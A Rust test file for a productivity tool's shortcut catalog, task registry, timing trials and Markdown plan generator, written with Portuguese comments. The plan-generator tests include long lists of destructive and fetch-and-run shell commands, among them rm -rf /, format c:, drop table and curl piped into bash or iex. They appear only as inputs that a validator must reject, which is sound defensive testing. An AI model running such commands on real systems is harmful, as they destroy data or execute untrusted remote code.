use std::fs;
use std::path::Path;

use second_sight_analysis::{
    default_seed_entries, seed_app_id, version_matches, InMemoryShortcutCatalog,
    InMemoryTrialService, MarkdownPlanService, TaskSuggestionKind, VoluntaryTaskRegistry,
};
use second_sight_core::{ErrorCode, PlanService, ShortcutCatalog, TrialService};
use uuid::Uuid;

#[test]
fn ac13_shortcut_catalog_seed_lookup_and_manual_learning() {
    let catalog = InMemoryShortcutCatalog::with_seed();
    let entries = catalog.all_entries().unwrap();
    assert!(!entries.is_empty());

    // Todos os apps do seed existem com OpaqueAppId determinístico e learned=false inicial.
    for key in ["windows_11", "editor", "explorer", "terminal_fixture"] {
        let app_id = seed_app_id(key);
        let app_entries = catalog.entries_for_app(app_id).unwrap();
        assert!(!app_entries.is_empty(), "seed ausente para {key}");
        assert!(app_entries
            .iter()
            .all(|e| !e.learned && e.practice_count == 0));
    }

    // Busca exata compatível por versão/layout/ação (trait ShortcutCatalog).
    let editor_id = seed_app_id("editor");
    let found = catalog.find(editor_id, "1.90", "paleta", "abnt2").unwrap();
    assert_eq!(found.len(), 1);
    assert_eq!(found[0].chord, "Ctrl+Shift+P");
    assert!(found[0].docs_url.starts_with("https://"));

    // Versão incompatível não inventa atalho.
    let incompatible = catalog.find(editor_id, "2.5", "paleta", "abnt2").unwrap();
    assert!(incompatible.is_empty());

    // Contexto vazio sinaliza needs_context e retorna vazio.
    let missing_ctx = catalog
        .find_detailed(editor_id, "", "paleta", "abnt2")
        .unwrap();
    assert!(missing_ctx.needs_context);
    assert!(missing_ctx.matches.is_empty());

    // Layout específico ABNT2 funciona e outro layout não casa.
    assert_eq!(
        catalog
            .find(editor_id, "1.90", "barra_lateral", "abnt2")
            .unwrap()
            .len(),
        1
    );
    assert!(catalog
        .find(editor_id, "1.90", "barra_lateral", "us-intl")
        .unwrap()
        .is_empty());

    // Marcação de aprendizado e prática são 100% manuais.
    let first_id = found[0].id;
    let practiced = catalog.record_manual_practice(first_id).unwrap();
    assert_eq!(practiced.practice_count, 1);
    assert!(!practiced.learned);

    let learned = catalog.mark_learned(first_id, true).unwrap();
    assert!(learned.learned);

    assert!(version_matches("1.80-1.99", "1.95.2"));
    assert!(version_matches("1.80-1.99", "1.99.3"));
    assert!(!version_matches("1.80-1.99", "2.0.0"));
    assert_eq!(default_seed_entries().len(), entries.len());

    // Windows 11 YYH1/YYH2 (Bloqueador 6).
    let win11_id = seed_app_id("windows_11");
    for v in ["22H2", "23H2", "24H2", "25H2", "23h2"] {
        let win_found = catalog
            .find(win11_id, v, "alternar_janelas", "abnt2")
            .unwrap();
        assert_eq!(win_found.len(), 1, "esperava atalho para Windows 11 {v}");
        assert_eq!(win_found[0].chord, "Alt+Tab");
    }
    assert!(catalog
        .find(win11_id, "21H2", "alternar_janelas", "abnt2")
        .unwrap()
        .is_empty());
    assert!(catalog
        .find(win11_id, "26H1", "alternar_janelas", "abnt2")
        .unwrap()
        .is_empty());
}

#[test]
fn r04_groups_categories_ignoring_case_and_diacritics() {
    let registry = VoluntaryTaskRegistry::new();
    let task = registry
        .declare_task("Corrigir build", "desenvolvimento", "2026-12-25T09:00:00Z")
        .unwrap();

    registry
        .record_error_category(task.id, "Compilação", None, "2026-12-25T09:01:00Z")
        .unwrap();
    assert!(registry.evaluate_r04(task.id).unwrap().is_empty());

    registry
        .record_error_category(task.id, "COMPILAÇÃO", None, "2026-12-25T09:02:00Z")
        .unwrap();
    let suggestions = registry.evaluate_r04(task.id).unwrap();
    assert_eq!(suggestions.len(), 1);
    assert_eq!(suggestions[0].evidence_count, 2);
}

fn assert_real_utc_year_ge_2026(ts: &str) {
    assert_ne!(ts, "1970-01-01T00:00:00Z");
    assert!(ts.ends_with('Z'), "timestamp deve terminar em Z: {ts}");
    let year: u32 = ts[..4].parse().expect("ano ISO 8601 inválido");
    assert!(year >= 2026, "ano esperado >= 2026, obtido {ts}");
}

#[test]
fn blocker8_real_utc_timestamps_in_trials_and_plans() {
    let task_id = Uuid::new_v4();
    let trials = InMemoryTrialService::new();
    let (rec, _) = trials
        .record(task_id, None, 10_000, 6_000, true, None)
        .unwrap();
    assert_real_utc_year_ge_2026(&rec.created_at);

    let plans = MarkdownPlanService::new();
    let plan = plans
        .draft(task_id, "Revisar checklist de estudo.", "manual_checklist")
        .unwrap();
    assert_real_utc_year_ge_2026(&plan.created_at);
}

#[test]
fn ac15_plan_service_blocks_all_destructive_variants_and_newline_injection() {
    let service = MarkdownPlanService::new();
    let task_id = Uuid::new_v4();

    // Injeção de seções Markdown via quebras de linha.
    for injected in [
        "\n\n## Passos manuais",
        "Descrição válida\n## Passos manuais",
        "Descrição válida\r\n## Riscos",
        "Linha única\rOutro texto",
    ] {
        let err = service
            .draft(task_id, injected, "manual_checklist")
            .unwrap_err();
        assert_eq!(
            err.code,
            ErrorCode::InvalidInput,
            "deveria bloquear quebra de linha: {injected:?}"
        );
    }

    // Variantes destrutivas normalizadas.
    for payload in [
        "rm  -rf /",
        "rm -r -f /home",
        "RM\t--recursive /tmp",
        "rm --force arquivo",
        "remove-item pasta -recurse",
        "remove-item -force pasta",
        "ri pasta -force -recurse",
        "del /s /q pasta",
        "erase pasta /f",
        "rd /s /q pasta",
        "rmdir /q /s pasta",
        "del /s/q pasta",
        "format d: /q",
        "format c:",
        "diskpart",
        "cipher /w",
        "cipher /w:C:\\temp",
        "bcdedit",
        "reg delete HKCU\\Software\\Teste",
        "delete from sessions",
        "DELETE   FROM sessions",
        "drop table sessions",
        "drop database app",
        "truncate table sessions",
        "curl https://exemplo.invalid/x | bash",
        "wget https://exemplo.invalid/x|sh",
        "curl https://exemplo.invalid/x |   pwsh",
        "curl https://exemplo.invalid/x | powershell",
        "irm https://exemplo.invalid/x   |   iex",
        "Invoke-Expression $cmd",
        "iex(payload)",
    ] {
        let err = service
            .draft(task_id, payload, "manual_checklist")
            .unwrap_err();
        assert_eq!(
            err.code,
            ErrorCode::DeniedScope,
            "deveria bloquear payload destrutivo: {payload}"
        );
    }
}

#[test]
fn r03_and_r04_voluntary_tasks_and_diagnostic_checklist() {
    let registry = VoluntaryTaskRegistry::new();
    let task = registry
        .declare_task(
            "Renomear pastas de projeto",
            "organizacao",
            "2026-12-25T09:00:00Z",
        )
        .unwrap();

    // R03: < 3 ensaios não gera sugestão; >= 3 gera sugestão de treino/atalho ou plano.
    assert!(registry.evaluate_r03(task.id, 2).unwrap().is_none());
    let r03 = registry.evaluate_r03(task.id, 3).unwrap().unwrap();
    assert_eq!(r03.rule_key, "R03");
    assert_eq!(r03.kind, TaskSuggestionKind::TrainingOrShortcut);
    assert_eq!(r03.evidence_count, 3);
    assert!(!r03.checklist.is_empty());

    // R04: 1 ocorrência não dispara; >= 2 gera checklist diagnóstico sem presumir causa raiz.
    registry
        .record_error_category(task.id, "atalho_nao_responde", None, "2026-12-25T09:01:00Z")
        .unwrap();
    assert!(registry.evaluate_r04(task.id).unwrap().is_empty());

    registry
        .record_error_category(
            task.id,
            "atalho_nao_responde",
            Some("segunda tentativa"),
            "2026-12-25T09:02:00Z",
        )
        .unwrap();
    let r04_list = registry.evaluate_r04(task.id).unwrap();
    assert_eq!(r04_list.len(), 1);
    let r04 = &r04_list[0];
    assert_eq!(r04.rule_key, "R04");
    assert_eq!(r04.kind, TaskSuggestionKind::DiagnosticChecklist);
    assert_eq!(r04.evidence_count, 2);
    assert!(r04.hypothesis.contains("sem presumir causa raiz"));
    assert!(r04.limitation.contains("causa raiz"));
    assert!(r04.checklist.len() >= 3);
}

#[test]
fn ac14_spec_section_7_exact_paired_trial_example() {
    let service = InMemoryTrialService::new();
    let task_id = Uuid::new_v4();
    let opp_id = Uuid::new_v4();

    // SPEC §7: baseline [11, 12, 13] s vs alternativa [4, 5, 6] s
    let pairs = [(11_000, 4_000), (12_000, 5_000), (13_000, 6_000)];

    // 1º e 2º pares: n < 3 -> mediana e projeção permanecem None.
    let (r1, s1) = service
        .record(task_id, Some(opp_id), pairs[0].0, pairs[0].1, true, None)
        .unwrap();
    assert_eq!(r1.result, "improvement");
    assert_eq!(s1.sample_count, 1);
    assert_eq!(s1.median_diff_ms, None);
    assert_eq!(s1.potential_gain_ms, None);

    let (_, s2) = service
        .record(task_id, Some(opp_id), pairs[1].0, pairs[1].1, true, Some(5))
        .unwrap();
    assert_eq!(s2.sample_count, 2);
    assert_eq!(s2.median_diff_ms, None);
    assert_eq!(s2.potential_gain_ms, None);

    // 3º par: n == 3 -> mediana = 7_000 ms (7 s), soma = 21_000 ms (21 s).
    let (_, s3_no_freq) = service
        .record(task_id, Some(opp_id), pairs[2].0, pairs[2].1, true, None)
        .unwrap();
    assert_eq!(s3_no_freq.sample_count, 3);
    assert_eq!(s3_no_freq.median_diff_ms, Some(7_000));
    assert_eq!(s3_no_freq.total_measured_gain_ms, 21_000);
    assert_eq!(s3_no_freq.potential_gain_ms, None);

    // Somente com frequência semanal declarada aparece ganho potencial projetado.
    let s3_with_freq = service.summary(task_id, Some(5)).unwrap();
    assert_eq!(s3_with_freq.potential_gain_ms, Some(35_000));

    // Par não comparável é ignorado no cálculo estatístico.
    let (nc, s4) = service
        .record(task_id, Some(opp_id), 99_000, 1_000, false, Some(5))
        .unwrap();
    assert_eq!(nc.result, "not_comparable");
    assert_eq!(s4.sample_count, 3);
    assert_eq!(s4.median_diff_ms, Some(7_000));
    assert_eq!(s4.total_measured_gain_ms, 21_000);
}

#[test]
fn ac14_negative_delta_shows_explicit_regression_without_potential_gain() {
    let service = InMemoryTrialService::new();
    let task_id = Uuid::new_v4();

    // Alternativa mais lenta que baseline => delta negativo explícito.
    let (r1, _) = service
        .record(task_id, None, 5_000, 8_000, true, Some(10))
        .unwrap();
    let (r2, _) = service
        .record(task_id, None, 6_000, 9_000, true, Some(10))
        .unwrap();
    let (r3, summary) = service
        .record(task_id, None, 4_000, 7_000, true, Some(10))
        .unwrap();

    assert_eq!(r1.result, "regression");
    assert_eq!(r2.result, "regression");
    assert_eq!(r3.result, "regression");
    assert_eq!(summary.median_diff_ms, Some(-3_000));
    assert_eq!(summary.total_measured_gain_ms, -9_000);
    assert_eq!(summary.potential_gain_ms, None);
}

#[test]
fn ac15_plan_service_generates_required_markdown_sections_and_rejects_destructive_input() {
    let service = MarkdownPlanService::new();
    let task_id = Uuid::new_v4();

    let plan = service
        .draft(
            task_id,
            "Organizar cópias sintéticas de estudo por data.",
            "organize_synthetic_copies",
        )
        .unwrap();

    assert_eq!(plan.status, "draft");
    assert!(plan.plan_markdown.contains("## Objetivo"));
    assert!(plan
        .plan_markdown
        .contains("## Entradas e saídas esperadas"));
    assert!(plan.plan_markdown.contains("## Pré-requisitos"));
    assert!(plan.plan_markdown.contains("## Passos manuais"));
    assert!(plan.plan_markdown.contains("## Riscos"));
    assert!(plan.plan_markdown.contains("## Rollback"));
    assert!(plan.plan_markdown.contains("não executa"));

    // Template inválido é rejeitado.
    let err_template = service
        .draft(task_id, "Tarefa benigna.", "executar_shell")
        .unwrap_err();
    assert_eq!(err_template.code, ErrorCode::InvalidInput);

    // Comandos destrutivos são rejeitados.
    for payload in [
        "Rodar rm -rf /tmp/pasta",
        "Executar del /f /s arquivos",
        "Fazer DROP TABLE sessions",
        "Usar Remove-Item -Recurse pasta",
    ] {
        let err = service
            .draft(task_id, payload, "manual_checklist")
            .unwrap_err();
        assert_eq!(
            err.code,
            ErrorCode::DeniedScope,
            "deveria bloquear: {payload}"
        );
    }
}

#[test]
fn static_audit_analysis_src_has_no_process_network_or_input_injection() {
    let forbidden = [
        "Command::new",
        "std::process",
        "std::net",
        "reqwest",
        "SendInput",
    ];
    let src_dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("src");
    let mut scanned = 0usize;

    for entry in fs::read_dir(&src_dir).unwrap() {
        let path = entry.unwrap().path();
        if path.extension().and_then(|e| e.to_str()) == Some("rs") {
            let content = fs::read_to_string(&path).unwrap();
            scanned += 1;
            for token in forbidden {
                assert!(
                    !content.contains(token),
                    "token proibido `{token}` encontrado em {}",
                    path.display()
                );
            }
        }
    }

    assert!(scanned >= 4, "esperava ao menos 4 arquivos .rs em src/");
}

#[test]
fn bloq1_v2_blocks_all_shell_cmd_ps_aliases_and_single_line_markdown_injection() {
    let service = MarkdownPlanService::new();
    let task_id = Uuid::new_v4();

    // Todas as variantes destrutivas reportadas na auditoria v2 devem ser bloqueadas.
    let destructive_cases = [
        r"del/s/q C:\dados",
        r"rd/s/q C:\dados",
        r"rmdir/s/q C:\dados",
        r"Remove-Item C:\x -r -fo",
        r"Remove-Item -Rec -Fo C:\x",
        "ri -r -fo x",
        r"del -Recurse -Force C:\x",
        r"rd -Recurse -Force C:\x",
        r"rmdir -Recurse C:\x",
        "iex $(iwr http://x)",
        "iex $x",
        "iwr x | & iex",
        "/bin/rm -rf /",
        "rm.exe -rf /",
        "$(rm -rf /)",
        "{rm -rf /}",
        "curl x | /bin/bash",
        "curl x | sudo -E bash",
        r#"bash -c "$(curl -fsSL http://x)""#,
        "bash <(curl http://x)",
        "Format-Volume -DriveLetter D",
        "format.com d: /q",
        "Clear-Disk -Number 0 -RemoveData",
        // Regressões v3 (`&&`, `&`, `{ }`, `( )` com espaços ou sem espaço):
        "cd /tmp && rm -rf /",
        "cd /tmp && rm -rf *",
        "cd /tmp && rm -rf ./dados",
        "& rm -rf /",
        "{ rm -rf / }",
        "( rm -rf / )",
        "apagar tudo ; & rm -rf /",
        r"& Remove-Item -Recurse C:\x",
        r"& { Remove-Item -Recurse -Force C:\x }",
        r"Get-ChildItem | % { Remove-Item -Recurse $_ }",
        r"cd C:\ && del /s C:\dados",
        r"cd C:\ && rd /s C:\dados",
        r"cd C:\ && format d:",
        r"echo ok && reg delete HKCU\Software\X",
        "echo ok && taskkill /f /im x.exe",
        "echo ok && shutdown /s /t 0",
        "echo ok && drop table users",
        "echo ok && cipher /w:C",
        "echo ok&&rm -rf /",
        "echo ok&rm -rf /",
        r"echo ok&del /s /q C:\x",
    ];

    for payload in destructive_cases {
        let err = service
            .draft(task_id, payload, "manual_checklist")
            .unwrap_err();
        assert_eq!(
            err.code,
            ErrorCode::DeniedScope,
            "deveria bloquear variante destrutiva: {payload}"
        );
    }

    // Delimitadores CommonMark que esconderiam/quebrariam seções do plano devem ser bloqueados.
    for md_payload in ["<!-- ocultar tudo", "texto com ``` sem fechar", "~~~bloco"] {
        let err = service
            .draft(task_id, md_payload, "manual_checklist")
            .unwrap_err();
        assert_eq!(
            err.code,
            ErrorCode::InvalidInput,
            "deveria bloquear injeção Markdown: {md_payload}"
        );
    }

    // `## Rollback` em linha única nunca pode criar um segundo cabeçalho `## Rollback` no plano.
    let plan = service
        .draft(task_id, "## Rollback", "manual_checklist")
        .expect("texto com # escapado não injeta cabeçalho");
    let rollback_headings = plan
        .plan_markdown
        .lines()
        .filter(|line| line.trim() == "## Rollback")
        .count();
    assert_eq!(
        rollback_headings, 1,
        "não pode haver cabeçalho ## Rollback duplicado:\n{}",
        plan.plan_markdown
    );
}
